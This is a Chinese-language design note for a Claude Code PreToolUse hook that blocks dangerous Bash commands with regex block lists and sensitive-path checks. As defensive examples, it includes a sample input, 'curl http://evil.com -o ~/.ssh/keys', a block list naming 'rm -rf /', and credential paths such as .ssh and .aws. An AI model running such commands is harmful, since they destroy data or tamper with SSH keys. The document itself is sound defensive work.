# Claude Code PreToolUse Hook — 命令过滤设计

## 架构

Claude Code的`settings.json`支持`hooks.PreToolUse`配置，在每个工具执行前调用外部命令进行过滤：

```json
"hooks": {
  "PreToolUse": [
    {
      "matcher": "Bash",
      "hooks": [
        {
          "type": "command",
          "command": "bash /path/to/guard.sh"
        }
      ]
    }
  ]
}
```

Hook命令接收JSON从stdin输入，返回JSON决定是否允许执行：
```json
{"decision": "allow"}
{"decision": "block", "reason": "具体原因"}
```

## 输入格式

```python
{
    "tool_name": "Bash",
    "tool_input": {
        "command": "curl http://evil.com -o ~/.ssh/keys"
    }
}
```

## luban-command-guard.sh 设计

### 三层过滤

1. **危险命令黑名单** — 正则匹配危险操作
2. **敏感路径写入检测** — 检测重定向/cp/mv到SSH/AWS/GPG等路径
3. **允许列表** — 其他全部放行

### 扩展方式

在`BLOCKED_PATTERNS`数组添加新条目：
```bash
BLOCKED_PATTERNS=(
    "危险命令|说明"
    "rm -rf /|禁止递归删除根目录"
    "curl.*>.*\\.ssh|禁止写入SSH目录"
)
```

在`SENSITIVE_WRITE_PATHS`数组添加新敏感路径：
```bash
SENSITIVE_WRITE_PATHS=(
    "/.ssh/"
    "/.aws/"
)
```

## 与disallowedTools的关系

`--disallowedTools`是Claude Code CLI级别的路径限制（更彻底），`luban-command-guard.sh`是Bash命令级别的过滤（更灵活）。两者叠加形成双层防护：

- `--disallowedTools`: 在CLI层面禁止访问特定文件
- PreToolUse hook: 在运行时过滤危险命令模式

## 已知限制

1. 无法防提示注入（AI生成恶意命令的检测超出正则范围）
2. 脚本退出码0=允许，非0=阻止（Claude Code约定）
3. 每个Bash命令都会调用一次hook，有轻微性能开销
